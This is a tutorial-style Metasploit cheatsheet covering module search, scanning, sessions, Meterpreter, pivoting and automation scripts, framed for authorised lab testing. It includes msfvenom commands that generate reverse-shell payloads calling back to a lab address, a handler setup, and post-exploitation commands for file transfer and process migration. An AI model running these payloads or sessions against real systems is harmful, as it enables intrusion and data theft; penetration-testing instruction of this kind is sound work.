---
title: "Metasploit Framework: A Practical Operator's Cheatsheet"
tags: ["metasploit","exploits","post-exploits","cheatsheet","cves"]
---
Metasploit Framework is an open-source penetration testing framework used to identify, validate and exploit security vulnerabilities. It provides modules for scanning services, enumerating targets, testing vulnerabilities, handling payloads, managing sessions and performing post-exploitation tasks. The useful part is having all of this in one place. Instead of writing a separate tool for every test, you can search for an existing module, inspect how it works, configure it and run it against a target in a controlled environment. Metasploit also gives you a way to organise an assessment. You can import Nmap results, store discovered hosts and services, manage credentials, record vulnerabilities and keep track of active sessions. It is also useful when developing and testing your own exploits. You can study existing modules, understand how they interact with a target and use the framework to handle the parts of an exploitation workflow that would otherwise need to be built separately. One thing worth remembering: a module is not a substitute for understanding the vulnerability. Read the code, check the requirements and verify what actually happened. A successful module execution does not automatically prove every claim about its impact. This cheatsheet covers the console, modules, scanning, exploits, payloads, sessions, Meterpreter, databases, pivoting, `msfvenom` and resource-script automation.

> **Note:** Use these commands against systems you own or have explicit permission to test. Exploitation and post-exploitation examples belong in an authorised lab.

---

## 1. Starting Metasploit

Start the console:

```
msfconsole
```

Start without the banner:

```
msfconsole -q
```

Check the installed version:

```
msfconsole --version
```

Start Metasploit with a resource script:

```
msfconsole -r automation.rc
```

Start quietly and execute a resource script:

```
msfconsole -q -r automation.rc
```

Execute a console command when starting Metasploit:

```
msfconsole -x "db_status"
```

### Database setup

Initialise the database:

```
sudo msfdb init
```

Check its status:

```
sudo msfdb status
```

Start the database:

```
sudo msfdb start
```

Stop the database:

```
sudo msfdb stop
```

Inside Metasploit, check the connection:

```
db_status
```

The database is not required for every Metasploit feature, but it makes managing assessment data considerably easier.

## 2. Understanding modules

Metasploit is built around modules. Each module has a particular job.

| Module      | Purpose                                          |
| ----------- | ------------------------------------------------ |
| `auxiliary` | Scanning, enumeration and supporting tasks       |
| `exploit`   | Attempts to exploit a vulnerability              |
| `payload`   | Code delivered or executed during exploitation   |
| `post`      | Actions performed through an established session |
| `encoder`   | Encodes payload data                             |
| `evasion`   | Tests certain detection-evasion scenarios        |
| `nop`       | Generates no-operation instructions              |

List available modules:

```
show all
```

List exploit modules:

```
show exploits
```

List auxiliary modules:

```
show auxiliary
```

List payloads:

```
show payloads
```

List post modules:

```
show post
```

List encoders:

```
show encoders
```

List NOP generators:

```
show nops
```

## 3. Searching for modules

The `search` command is one of the commands you'll use constantly.

Search by product or service:

```
search apache
search nginx
search openssh
search samba
search wordpress
```

Search for a CVE:

```
search cve:2021-44228
```

Search by module type:

```
search type:exploit
search type:auxiliary
search type:post
```

Search by platform:

```
search platform:linux
search platform:windows
```

Combine search filters:

```
search type:exploit platform:linux
search type:auxiliary name:ssh
search type:exploit cve:2021-44228
```

Search by module name:

```
search name:ftp
search name:wordpress
```

Inspect a search result:

```
info 0
```

You can search by product, service, vulnerability or module type. Once you find something relevant, inspect its references and source code before using it.

Don't assume a module is suitable because its name looks relevant. Check the affected versions, target requirements and options.

## 4. Loading and configuring modules

Load an auxiliary module:

```
use auxiliary/scanner/http/title
```

Load an exploit module:

```
use exploit/example/module
```

View module information:

```
info
```

View detailed information:

```
info -d
```

Show required and optional settings:

```
show options
```

Show advanced settings:

```
show advanced
```

Show compatible targets:

```
show targets
```

Select a target:

```
set TARGET 0
```

Show compatible payloads:

```
show payloads
```

Return to the main console:

```
back
```

Clear the current module's settings:

```
unset all
```

Set an option:

```
set RHOSTS 192.168.56.101
set RPORT 80
```

Set a global option:

```
setg RHOSTS 192.168.56.101
```

Remove a global option:

```
unsetg RHOSTS
```

Global settings are useful when multiple modules need the same value. Be careful with them: a setting left over from another module can cause you to test the wrong target.

## 5. Common module options

These are some of the options you'll see regularly.

| Option      | Meaning                                     |
| ----------- | ------------------------------------------- |
| `RHOSTS`    | Remote target address or range              |
| `RHOST`     | Remote target address, used by some modules |
| `RPORT`     | Remote service port                         |
| `LHOST`     | Local address used for a callback           |
| `LPORT`     | Local listening port                        |
| `TARGET`    | Target selection                            |
| `PAYLOAD`   | Payload to use                              |
| `THREADS`   | Number of concurrent threads                |
| `SSL`       | Enable SSL/TLS                              |
| `TARGETURI` | Target application path                     |
| `VHOST`     | Virtual host value                          |
| `USERNAME`  | Username                                    |
| `PASSWORD`  | Password                                    |
| `DOMAIN`    | Domain name                                 |

Example configuration:

```
set RHOSTS 192.168.56.101
set RPORT 8080
set SSL false
set THREADS 10
set TARGETURI /app/
```

Run the module:

```
run
```

Some modules also accept options directly:

```
run RHOSTS=192.168.56.101 RPORT=8080
```

Always check `show options` before running a module. Required values are not optional, and incorrect target details can waste an entire test.

## 6. Auxiliary modules

Auxiliary modules are useful for gathering information and testing services without running an exploit.

### HTTP title scanner

```
use auxiliary/scanner/http/title
set RHOSTS 192.168.56.101
set RPORT 80
run
```

### TCP port scanner

```
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.56.101
set PORTS 1-1024
set THREADS 10
run
```

### SSH version scanner

```
use auxiliary/scanner/ssh/ssh_version
set RHOSTS 192.168.56.101
set RPORT 22
run
```

### FTP version scanner

```
use auxiliary/scanner/ftp/ftp_version
set RHOSTS 192.168.56.101
set RPORT 21
run
```

### SMB version scanner

```
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.56.101
set RPORT 445
run
```

### HTTP version scanner

```
use auxiliary/scanner/http/http_version
set RHOSTS 192.168.56.101
set RPORT 80
run
```

### MySQL version scanner

```
use auxiliary/scanner/mysql/mysql_version
set RHOSTS 192.168.56.101
set RPORT 3306
run
```

### SNMP enumeration

```
use auxiliary/scanner/snmp/snmp_enum
set RHOSTS 192.168.56.101
set RPORT 161
run
```

Module paths and options can change between Framework releases. If a module differs on your installation, check it with `info` and `show options`.

## 7. Exploit module workflow

The basic workflow is:

1. Identify the service or application.
2. Determine its version and configuration.
3. Search for a relevant vulnerability or module.
4. Read the module information.
5. Check the target requirements.
6. Configure the options.
7. Run the test in an authorised environment.
8. Verify the result independently.

Search for a module:

```
search type:exploit name:apache
```

Load it:

```
use exploit/example/module
```

Inspect it:

```
info
show options
show targets
```

Configure the target:

```
set RHOSTS 192.168.56.101
set RPORT 8080
```

Check whether the module supports vulnerability validation:

```
check
```

Run the module:

```
exploit
```

You can also use:

```
run
```

Not every module implements `check`. An unsupported check does not mean the target is vulnerable or safe. It means the module cannot perform that particular validation.

A failed exploit also does not automatically mean the vulnerability is absent. The target might be patched, configured differently or outside the module's supported range.

## 8. Payloads

A payload is the code that runs as part of an exploitation workflow. Depending on the module and payload, it might open a command shell, create a session or perform another action.

Metasploit has two common payload structures.

**Single payloads**

A single payload contains its functionality in one payload.

**Staged payloads**

A staged payload uses a smaller initial component, called a stager, to deliver a larger stage.

You'll see names such as:

```
windows/x64/meterpreter/reverse_tcp
linux/x64/shell/reverse_tcp
```

A payload name gives you information about its platform, architecture, functionality and connection method.

### Reverse payloads

A reverse payload connects back to the machine running the handler.

### Bind payloads

A bind payload opens a listening service on the target, allowing the testing machine to connect to it.

### Meterpreter payloads

Meterpreter provides an interactive session with additional functionality beyond a basic command shell.

List payloads:

```
show payloads
```

Search for Meterpreter payloads:

```
search type:payload meterpreter
```

Inspect a payload:

```
info payload/windows/x64/meterpreter/reverse_tcp
```

Set a compatible payload:

```
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

Configure the callback:

```
set LHOST 192.168.56.1
set LPORT 4444
```

The callback address must be reachable from the target. If you're testing across a VPN or lab network, make sure you're using the correct interface address.

## 9. Database and workspaces

The database stores information gathered during an assessment.

Check database status:

```
db_status
```

### Workspaces

Workspaces keep separate assessments organised.

List workspaces:

```
workspace
```

Create a workspace:

```
workspace -a lab
```

Switch to a workspace:

```
workspace lab
```

Delete a workspace:

```
workspace -d lab
```

Show workspace help:

```
workspace -h
```

Use separate workspaces for separate environments. It keeps results from different assessments from getting mixed together.

### Hosts

List discovered hosts:

```
hosts
```

Show host information:

```
hosts -v
```

Search for a host:

```
hosts 192.168.56.101
```

### Services

List discovered services:

```
services
```

Filter by port:

```
services -p 80
```

Filter by service name:

```
services -S http
```

### Credentials

List stored credentials:

```
creds
```

### Vulnerabilities

List recorded vulnerabilities:

```
vulns
```

### Loot

List collected loot:

```
loot
```

### Notes

List stored notes:

```
notes
```

The database is particularly useful when working through a larger environment. You can return to the console and see what has already been discovered rather than repeating the same enumeration.

## 10. Nmap integration

You can run Nmap from inside Metasploit using `db_nmap`. When the database is connected, discovered hosts and services can be stored in the current workspace.

Basic scan:

```
db_nmap 192.168.56.101
```

Scan common ports:

```
db_nmap -F 192.168.56.101
```

Scan all TCP ports:

```
db_nmap -p- 192.168.56.101
```

Detect service versions:

```
db_nmap -sV 192.168.56.101
```

Service detection and default scripts:

```
db_nmap -sV -sC 192.168.56.101
```

Scan a specific port range:

```
db_nmap -p 1-1024 192.168.56.101
```

Scan a lab subnet:

```
db_nmap 192.168.56.0/24
```

Review the results:

```
hosts
services
```

Import an existing Nmap XML file:

```
db_import /path/to/scan.xml
```

Export database data:

```
db_export -f xml /tmp/metasploit.xml
```

Nmap handles the scanning. Metasploit gives you somewhere to store and work with the results.

## 11. Managing sessions

When a module successfully opens a session, Metasploit assigns it an ID.

List active sessions:

```
sessions
```

Show detailed session information:

```
sessions -l -v
```

Interact with a session:

```
sessions -i 1
```

Background the current session:

```
background
```

Interact with the most recently opened session:

```
sessions -i -1
```

Terminate a session:

```
sessions -k 1
```

Terminate all sessions:

```
sessions -K
```

Get session command help:

```
sessions -h
```

A session is an established interaction with a target. A job is a background task running inside Metasploit. They're not the same thing.

## 12. Meterpreter

Meterpreter is one of the most recognisable parts of Metasploit. It provides an interactive environment with commands for inspecting the host, managing files, viewing processes and gathering system information.

Interact with a Meterpreter session:

```
sessions -i 1
```

Check the current user:

```
getuid
```

Check system information:

```
sysinfo
```

Check the current process ID:

```
getpid
```

### Filesystem

Print the current directory:

```
pwd
```

List files:

```
ls
```

Change directory:

```
cd /tmp
```

Download a file:

```
download /path/to/remote/file
```

Upload a file:

```
upload /path/to/local/file /path/to/remote/
```

Remove a file:

```
rm /path/to/file
```

### Process management

List processes:

```
ps
```

Get the current process ID:

```
getpid
```

Migrate to a compatible process:

```
migrate 1234
```

Process migration depends on permissions, architecture and process compatibility.

### Network information

View network interfaces:

```
ipconfig
```

View network connections:

```
netstat
```

### Shell

Open a system shell:

```
shell
```

Return from the shell:

```
exit
```

### Screenshots

Capture a screenshot where the target platform and session support it:

```
screenshot
```

### Extensions and help

Show available commands:

```
help
```

Meterpreter commands depend on the platform, payload and loaded extensions. If a command isn't available, check `help` and the session's capabilities.

## 13. Pivoting and port forwarding

Pivoting allows you to use an established session to reach another network that is not directly accessible from your testing machine.

Imagine you have access to a lab host with two network interfaces. One interface is reachable from your testing machine, while the other connects to an internal network.

The session can provide a route into that internal network.

Inspect available routes:

```
route
```

Check route command syntax:

```
route -h
```

Meterpreter also supports port forwarding.

View port forwarding help:

```
portfwd -h
```

Add a local port forward:

```
portfwd add -l 8080 -p 80 -r 192.168.56.102
```

List forwards:

```
portfwd list
```

Delete a forward:

```
portfwd delete -l 8080
```

Remove all forwards:

```
portfwd flush
```

The example listens on local port `8080` and forwards connections through the session to port `80` on `192.168.56.102`.

Port forwarding and routing are not the same thing. Port forwarding maps a local port to a remote service. Routing allows traffic to reach a network through a session.

## 14. Jobs

Jobs are background tasks running inside Metasploit.

List active jobs:

```
jobs
```

Show verbose job information:

```
jobs -v
```

Terminate a specific job:

```
jobs -k 0
```

Terminate all jobs:

```
jobs -K
```

A handler can run as a background job, allowing you to return to the main console while it waits for a connection.

## 15. Multi/Handler

The `multi/handler` module handles incoming connections from compatible payloads.

Load the handler:

```
use exploit/multi/handler
```

Select the matching payload:

```
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

Set the local listening address:

```
set LHOST 192.168.56.1
```

Set the listening port:

```
set LPORT 4444
```

Check the configuration:

```
show options
```

Start the handler as a background job:

```
exploit -j
```

List jobs:

```
jobs
```

The handler must match the payload's communication method and configuration. If the payload expects a different listener, the connection will not work.

## 16. Msfvenom

`msfvenom` is Metasploit's payload generation and encoding tool. It replaced the older `msfpayload` and `msfencode` utilities.

Show help:

```
msfvenom --help
```

List available payloads:

```
msfvenom -l payloads
```

List output formats:

```
msfvenom -l formats
```

List encoders:

```
msfvenom -l encoders
```

List platforms:

```
msfvenom -l platforms
```

List architectures:

```
msfvenom -l archs
```

### Inspect payload options

```
msfvenom -p windows/x64/meterpreter/reverse_tcp --list-options
```

### Generate a payload for an isolated lab

Example: generate a Windows executable for a controlled test environment.

```
msfvenom -p windows/x64/meterpreter/reverse_tcp \
LHOST=192.168.56.1 \
LPORT=4444 \
-f exe \
-o lab_payload.exe
```

Generate raw output:

```
msfvenom -p linux/x64/shell_reverse_tcp \
LHOST=192.168.56.1 \
LPORT=4444 \
-f raw \
-o payload.bin
```

Generate an ELF file:

```
msfvenom -p linux/x64/shell_reverse_tcp \
LHOST=192.168.56.1 \
LPORT=4444 \
-f elf \
-o payload.elf
```

Generate C-formatted output:

```
msfvenom -p linux/x64/shell_reverse_tcp \
LHOST=192.168.56.1 \
LPORT=4444 \
-f c
```

### Useful options

| Option       | Description               |
| ------------ | ------------------------- |
| `-p`         | Select a payload          |
| `-f`         | Set the output format     |
| `-o`         | Write output to a file    |
| `-a`         | Set architecture          |
| `--platform` | Set target platform       |
| `-e`         | Select an encoder         |
| `-i`         | Set encoding iterations   |
| `-b`         | Specify bad characters    |
| `-l`         | List available components |

The output format needs to match how the payload will be used. An ELF executable, raw shellcode and C-formatted byte array are not interchangeable.

Encoding does not make a payload undetectable. It changes the representation of the payload and may help with specific constraints, such as bad characters. Don't treat an encoder as an antivirus bypass.

## 17. Resource scripts (.rc) and automation

This is one of the features worth getting comfortable with.

Metasploit resource scripts are plain-text files containing console commands. They use the `.rc` extension and allow you to execute a sequence of commands without entering each one manually.

If you repeatedly run the same enumeration steps, configure the same module or prepare the same lab environment, a resource script saves time and makes the process repeatable.

### Create a resource script

Create a file:

```
nano lab.rc
```

Add Metasploit commands:

```
workspace -a lab
workspace lab

db_status

db_nmap -sV -sC 192.168.56.101

hosts
services
```

Save the file.

Execute it from the Linux shell:

```
msfconsole -r lab.rc
```

Or run it from an existing Metasploit console:

```
resource lab.rc
```

Metasploit executes the commands in the file in order.

### Record commands with makerc

You don't have to write every resource script from scratch.

Metasploit can save commands from your current console session into a resource script using `makerc`.

For example:

```
makerc /tmp/my-workflow.rc
```

This creates a resource script containing the recorded console commands.

You can then inspect and edit it:

```
nano /tmp/my-workflow.rc
```

This is useful when you've manually worked through a sequence of commands and want to reuse that workflow later.

### Automate module execution

You can put module configuration and execution directly into a resource script.

Create the file:

```
nano http-check.rc
```

Add:

```
spool /tmp/http-check.log

workspace -a http-lab
workspace http-lab

use auxiliary/scanner/http/title
set RHOSTS 192.168.56.101
set RPORT 80
run

back

services
hosts

spool off
```

Run it:

```
msfconsole -q -r http-check.rc
```

This script:

1. Starts logging console output.
2. Creates and selects a workspace.
3. Loads the HTTP title scanner.
4. Configures the target.
5. Executes the module.
6. Returns to the main console.
7. Displays the stored host and service information.
8. Stops logging.

You now have a repeatable workflow instead of manually entering the same commands every time.

### Automate Nmap enumeration

Create another resource script:

```
nano enumeration.rc
```

Contents:

```
spool /tmp/enumeration.log

workspace -a enumeration-lab
workspace enumeration-lab

db_status

db_nmap -sV -sC 192.168.56.101

hosts
services

spool off
```

Execute:

```
msfconsole -q -r enumeration.rc
```

The scan results are stored in the active workspace when the database is connected.

### Run multiple resource scripts

You can use more than one resource script during an assessment.

Create separate files for separate tasks:

```
recon.rc
http-check.rc
assessment.rc
```

Run one from the console:

```
resource recon.rc
```

Then run another:

```
resource http-check.rc
```

You can also invoke a resource script from another resource script:

```
resource recon.rc
resource http-check.rc
```

This lets you split a larger workflow into smaller scripts instead of maintaining one enormous file.

### Use resource scripts with startup options

Start Metasploit and automatically execute a script:

```
msfconsole -q -r enumeration.rc
```

Execute a single console command at startup:

```
msfconsole -x "db_status"
```

For a repeatable sequence of commands, a `.rc` file is usually easier to maintain than a long startup command.

### Resource script tips

- Keep separate scripts for enumeration, module testing and reporting.
- Use `spool` when you want a record of console output.
- Use workspaces to keep assessment data separated.
- Inspect scripts before executing them.
- Use absolute paths for log files when running scripts from different directories.
- Check that the database is connected before relying on database commands.
- Remember that a resource script executes commands; it does not automatically validate whether their results are correct.

Resource scripts are particularly useful for repeatable lab testing, demonstrations and assessment workflows. Once you've built a reliable sequence, you can run it again without manually configuring every module.

## 18. Plugins

Plugins extend Metasploit with additional functionality.

Load a plugin:

```
load plugin_name
```

Check plugin-specific help:

```
help
```

Plugin availability depends on your installed Framework version and plugin files.

Some plugins provide integrations with other security tools, while others add console functionality or automate specific tasks.

## 19. Custom module paths

Metasploit supports custom modules, which is useful when developing or testing your own code.

A common system module directory is:

```
/usr/share/metasploit-framework/modules/
```

User-specific modules are commonly stored under:

```
~/.msf4/modules/
```

Example custom module structure:

```
~/.msf4/modules/
└── auxiliary/
    └── scanner/
        └── custom/
            └── example.rb
```

After adding a module, reload the module tree:

```
reload_all
```

Search for the module:

```
search example
```

If it doesn't appear, check the directory structure, Ruby syntax and module metadata.

## 20. Logging and output

Logging is useful when you need to review what happened during an assessment.

Start console logging:

```
spool /tmp/metasploit.log
```

Stop logging:

```
spool off
```

Save recorded console commands as a resource script:

```
makerc /tmp/session.rc
```

Clear the console:

```
clear
```

Show available commands:

```
help
```

Get command-specific help:

```
sessions -h
jobs -h
workspace -h
db_export -h
resource -h
```

Keep your logs and test results organised. If you're documenting a vulnerability, record the target version, module used, configuration, output and steps needed to reproduce the result.

## 21. HTTP tracing with HttpTrace

When you're working with HTTP-based modules, sometimes the module's final output isn't enough. You need to see the actual request Metasploit sends and the response it receives.

`HttpTrace` allows you to inspect HTTP traffic generated by modules that use Metasploit's HTTP client functionality. This is particularly useful when debugging web modules, investigating unexpected responses and checking whether a module is sending the request you expect.

### Enable HttpTrace

Load an HTTP module:

```
use auxiliary/scanner/http/title
```

Inspect its options:

```
show options
show advanced
```

Enable HTTP tracing:

```
set HttpTrace true
```

Enable verbose output as well:

```
set VERBOSE true
```

Run the module:

```
run
```

Metasploit will display the HTTP requests and responses supported by the module's HTTP client.

### Example HTTP request

A trace may show a request similar to:

```
GET / HTTP/1.1
Host: 192.168.56.101
User-Agent: Metasploit
```

And the corresponding response:

```
HTTP/1.1 200 OK
Server: Apache
Content-Type: text/html
```

The actual headers, request path and response depend on the module and target.

### Display headers only

Some HTTP client implementations also support:

```
set HttpTraceHeadersOnly true
```

This limits the trace to HTTP headers rather than displaying the full request and response bodies.

Check `show advanced` to confirm whether the option is available to the module you're using.

### Send HTTP traffic through Burp Suite

You can configure a supported module to send its HTTP traffic through Burp Suite's proxy.

```
set Proxies HTTP:127.0.0.1:8080
set HttpTrace true
set VERBOSE true
run
```

This lets you inspect the traffic in Burp Suite while also seeing Metasploit's own HTTP trace output.

### Useful debugging combination

You can combine HTTP tracing with console logging:

```
spool /tmp/http-debug.log

set VERBOSE true
set HttpTrace true

run

spool off
```

Inspect the saved output:

```
less /tmp/http-debug.log
```

This gives you a record of the requests, responses and additional module output for later analysis.

### When HttpTrace is useful

- Checking the exact HTTP method and request path.
- Inspecting headers sent by a module.
- Seeing the response status and headers.
- Investigating unexpected redirects.
- Checking cookies and session handling.
- Comparing the module's requests with a manual request.
- Debugging why an HTTP module isn't behaving as expected.

**Important:** `HttpTrace` is not a global packet sniffer. It applies to HTTP traffic handled through the relevant Metasploit HTTP client functionality. Modules using other networking implementations may not expose it.

HTTP traces can also contain cookies, credentials, tokens and other sensitive data. Review the output before sharing it.

---

## 22. Troubleshooting

### Database is not connected

Check the database:

```
db_status
```

From the system shell:

```
sudo msfdb status
sudo msfdb start
```

### Module not found

Search for the module:

```
search module_name
```

Reload modules:

```
reload_all
```

Check custom module paths and file permissions.

### Resource script fails

Check that the file exists:

```
ls -l automation.rc
```

Inspect its contents:

```
cat automation.rc
```

Run it from the console:

```
resource automation.rc
```

Check for invalid commands, incorrect module paths and missing options. A resource script cannot make an unsupported command valid.

### Payload does not connect

Check the following:

- Is the handler running?
- Does the handler use the same payload?
- Is `LHOST` reachable from the target?
- Does the listening port match?
- Is a firewall blocking the connection?
- Is the payload compatible with the target architecture and platform?

### Exploit does not work

Check the target version and configuration. Read the module's references and inspect its source code. Confirm that the target meets the module's requirements.

### Session closes immediately

Check the payload configuration, network connectivity and target process behaviour. Review the console output and session information before changing options at random.

---

## 23. Practical assessment workflow

A typical assessment might look like this.

**1. Start Metasploit**

```
msfconsole
```

**2. Check the database**

```
db_status
```

**3. Create a workspace**

```
workspace -a lab-assessment
```

**4. Enumerate the target**

```
db_nmap -sV -sC 192.168.56.101
```

**5. Review discovered services**

```
hosts
services
```

**6. Search for relevant modules**

```
search type:auxiliary name:http
search type:exploit name:apache
```

**7. Inspect the module**

```
info
show options
show targets
```

**8. Validate the requirements**

Check the application version, configuration, module references and whether the module supports a vulnerability check.

**9. Run the test**

Configure the required options and execute the module in the authorised lab.

**10. Record the results**

```
hosts
services
vulns
notes
loot
```

**11. Review sessions and jobs**

```
sessions
jobs
```

**12. Export the assessment data**

```
db_export -f xml /tmp/lab-assessment.xml
```

**13. Save the workflow**

Use `makerc` to save the commands you want to reuse:

```
makerc /tmp/lab-assessment.rc
```

You can edit that file and run it again:

```
msfconsole -q -r /tmp/lab-assessment.rc
```

This gives you a repeatable workflow and a record of the commands used during the assessment.

---

## 24. Commands worth keeping close

| Command                 | What it does                               |
| ----------------------- | ------------------------------------------ |
| `msfconsole`            | Start Metasploit                           |
| `msfconsole -q`         | Start without the banner                   |
| `msfconsole -r file.rc` | Start and execute a resource script        |
| `search`                | Search modules                             |
| `use`                   | Load a module                              |
| `info`                  | Show module information                    |
| `show options`          | Display module settings                    |
| `show payloads`         | Display compatible payloads                |
| `set`                   | Configure an option                        |
| `setg`                  | Set a global option                        |
| `unset`                 | Remove a module option                     |
| `run`                   | Execute a module                           |
| `exploit`               | Execute an exploit module                  |
| `check`                 | Check vulnerability where supported        |
| `back`                  | Leave the current module                   |
| `sessions`              | Manage active sessions                     |
| `jobs`                  | Manage background jobs                     |
| `workspace`             | Manage workspaces                          |
| `hosts`                 | List discovered hosts                      |
| `services`              | List discovered services                   |
| `creds`                 | List stored credentials                    |
| `vulns`                 | List recorded vulnerabilities              |
| `loot`                  | List collected loot                        |
| `notes`                 | List stored notes                          |
| `db_nmap`               | Run Nmap with database integration         |
| `db_import`             | Import scan data                           |
| `db_export`             | Export database data                       |
| `spool`                 | Log console output                         |
| `resource`              | Execute a resource script                  |
| `makerc`                | Save console commands to a resource script |
| `reload_all`            | Reload modules                             |
| `help`                  | Show available commands                    |
| `exit`                  | Exit Metasploit                            |

## 25. Example command outputs

Knowing the command is one thing. Knowing what its output is telling you is another.

The examples below show typical Metasploit console output and how to interpret it. Exact formatting, module results and version information can vary between Framework releases.

### Starting Metasploit

```bash
msfconsole -q
```

Example output:

```text
       =[ metasploit v6.x.x-dev                           ]
+ -- --=[ 2,500+ exploits - 1,300+ auxiliary - 400+ post  ]
+ -- --=[ 1,700+ payloads - 50+ encoders - 12+ nops       ]

msf6 >
```

The `msf6 >` prompt indicates that the console is ready to accept commands.

### Checking database connectivity

```text
db_status
```

Example output when connected:

```text
[*] Connected to msf. Connection type: postgresql.
```

Example output when disconnected:

```text
[*] Failed to connect to the database
```

If the database is unavailable, commands that depend on stored assessment data may not work as expected.

### Searching for modules

```text
search type:auxiliary name:http
```

Example output:

```text
Matching Modules
================

   #  Name                              Disclosure Date  Rank
   -  ----                              ---------------  ----
   0  auxiliary/scanner/http/title       .                normal
   1  auxiliary/scanner/http/http_version .               normal
   2  auxiliary/scanner/http/robots_txt  .                normal
   3  auxiliary/scanner/http/dir_scanner .                normal

Interact with a module by name or index.
For example info 3, use 3 or use auxiliary/scanner/http/dir_scanner
```

The results show modules matching the search criteria. The index can be used to inspect or load a result.

```text
info 0
```

Example output:

```text
       Name: HTTP Server Title Scanner
     Module: auxiliary/scanner/http/title
    License: Metasploit Framework License
       Rank: Normal

Provided by:
  Metasploit

Basic options:
  Name       Current Setting  Required  Description
  ----       ---------------  --------  -----------
  Proxies                     no        A proxy chain
  RHOSTS                      yes       The target host(s)
  RPORT      80               yes       The target port
  SSL        false            no        Negotiate SSL/TLS
  TARGETURI  /                yes       The path to request
  THREADS    1                yes       Number of concurrent threads
```

The information tells you what the module does, which options it accepts and which settings are required.

### Loading a module and inspecting options

```text
use auxiliary/scanner/http/title
show options
```

Example output:

```text
Module options (auxiliary/scanner/http/title):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain
   RHOSTS                      yes       The target host(s)
   RPORT      80               yes       The target port
   SSL        false            no        Negotiate SSL/TLS
   TARGETURI  /                yes       The path to request
   THREADS    1                yes       Number of concurrent threads
```

After configuring the target:

```text
set RHOSTS 192.168.56.101
set RPORT 80
```

You might see:

```text
RHOSTS => 192.168.56.101
RPORT => 80
```

Metasploit confirms that the values have been assigned. This does not mean the target is reachable yet.

### Running an HTTP title scanner

```text
run
```

Example output:

```text
[*] 192.168.56.101:80 - HTTP title: Welcome to Apache
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

The scanner has connected to the HTTP service and retrieved its page title.

A successful scan does not establish that the web server is vulnerable. It only confirms what the module was designed to retrieve.

### Running a TCP port scan

```text
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.56.101
set PORTS 22,80,443,8080
run
```

Example output:

```text
[+] 192.168.56.101:22 - TCP OPEN
[+] 192.168.56.101:80 - TCP OPEN
[-] 192.168.56.101:443 - TCP CLOSED
[+] 192.168.56.101:8080 - TCP OPEN
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

Here, ports `22`, `80` and `8080` accepted TCP connections. Port `443` was reported as closed.

The output is useful for identifying exposed services, but service detection is still needed to determine what is running on each port.

### Nmap integration output

```text
db_nmap -sV -sC 192.168.56.101
```

Example output:

```text
Starting Nmap 7.x ( https://nmap.org )

Nmap scan report for 192.168.56.101
Host is up (0.0012s latency).

PORT     STATE  SERVICE  VERSION
22/tcp   open   ssh      OpenSSH 9.x
80/tcp   open   http     Apache httpd 2.4.x
8080/tcp open   http     Apache Tomcat

Service detection performed.

[*] Nmap: Nmap done: 1 IP address (1 host up) scanned
```

The scan identifies open ports and attempts to determine the services and versions behind them.

Review the imported information inside Metasploit:

```text
hosts
services
```

Example `hosts` output:

```text
Hosts
=====

address          mac  name  os_name  os_flavor  os_sp  purpose
-------          ---  ----  -------  ---------  -----  -------
192.168.56.101                    Unknown             server
```

Example `services` output:

```text
Services
========

host             port  proto  name  state  info
----             ----  -----  ----  -----  ----
192.168.56.101   22    tcp    ssh   open   OpenSSH 9.x
192.168.56.101   80    tcp    http  open   Apache httpd 2.4.x
192.168.56.101   8080  tcp    http  open   Apache Tomcat
```

The database stores the discovered information in the active workspace, provided the database is connected.

### Checking module vulnerability support

```text
check
```

Example output when a module reports a vulnerable target:

```text
[+] 192.168.56.101:8080 - The target appears to be vulnerable.
```

Example output when it reports the target as safe:

```text
[-] 192.168.56.101:8080 - The target is not vulnerable.
```

Example output when the check is unsupported:

```text
[*] The target does not support check.
```

The exact messages depend on the module. A check result is only as reliable as the validation logic implemented by that module.

### Session output

List active sessions:

```text
sessions
```

Example output:

```text
Active sessions
===============

  Id  Name  Type                   Information
  --  ----  ----                   -----------
  1         meterpreter x64/linux  user @ lab-host
```

View detailed information:

```text
sessions -l -v
```

Example output:

```text
Active sessions
===============

  Id  Name  Type                   Information
  --  ----  ----                   -----------
  1         meterpreter x64/linux  user @ lab-host

  Session details:
    Target: 192.168.56.101
    Platform: Linux
    Architecture: x64
```

Interact with the session:

```text
sessions -i 1
```

Example output:

```text
[*] Starting interaction with 1...

meterpreter >
```

The prompt changes from the Metasploit console to the Meterpreter session.

### Meterpreter system information

```text
sysinfo
```

Example output:

```text
Computer        : lab-host
OS              : Linux 6.x
Architecture    : x64
System Language : en_US
Meterpreter     : x64/linux
```

Check the current user:

```text
getuid
```

Example output:

```text
Server username: user
```

Check the process ID:

```text
getpid
```

Example output:

```text
Current pid: 2418
```

These commands provide information about the environment in which the session is running.

### Background jobs

List running jobs:

```text
jobs
```

Example output:

```text
Jobs
====

  Id  Name
  --  ----
  0   Exploit: multi/handler
```

A handler running as a background job remains active while you return to the main console.

### HTTP tracing output

With HTTP tracing enabled:

```text
set HttpTrace true
set VERBOSE true
run
```

A trace may look similar to this:

```text
[*] 192.168.56.101:80 - Sending HTTP request

GET / HTTP/1.1
Host: 192.168.56.101
User-Agent: Metasploit

[*] Received HTTP response

HTTP/1.1 200 OK
Date: Sat, 06 Dec 2026 12:00:00 GMT
Server: Apache
Content-Type: text/html
Content-Length: 1256
```

This is an illustrative trace, not guaranteed output from every module. The HTTP client implementation and module determine what gets displayed.

The useful part is being able to inspect what the module actually sends and what the server returns, rather than relying exclusively on the module's final status message.

### Msfvenom output

For example, inspect the available options for a payload:

```bash
msfvenom -p linux/x64/shell_reverse_tcp --list-options
```

Example output:

```text
Options for payload/linux/x64/shell_reverse_tcp:

Name   Current Setting  Required  Description
----   ---------------  --------  -----------
LHOST                   yes       The listen address
LPORT  4444             yes       The listen port
```

Generate a payload for an isolated lab:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f elf -o payload.elf
```

Example output:

```text
[-] No platform was selected, choosing Msf::Module::Platform::Linux
[-] No arch selected, selecting arch: x64
No encoder specified, outputting raw payload
Payload size: 123 bytes
Final size of elf file: 228 bytes
Saved as: payload.elf
```

The reported sizes depend on the selected payload and generated file. They are not fixed values.

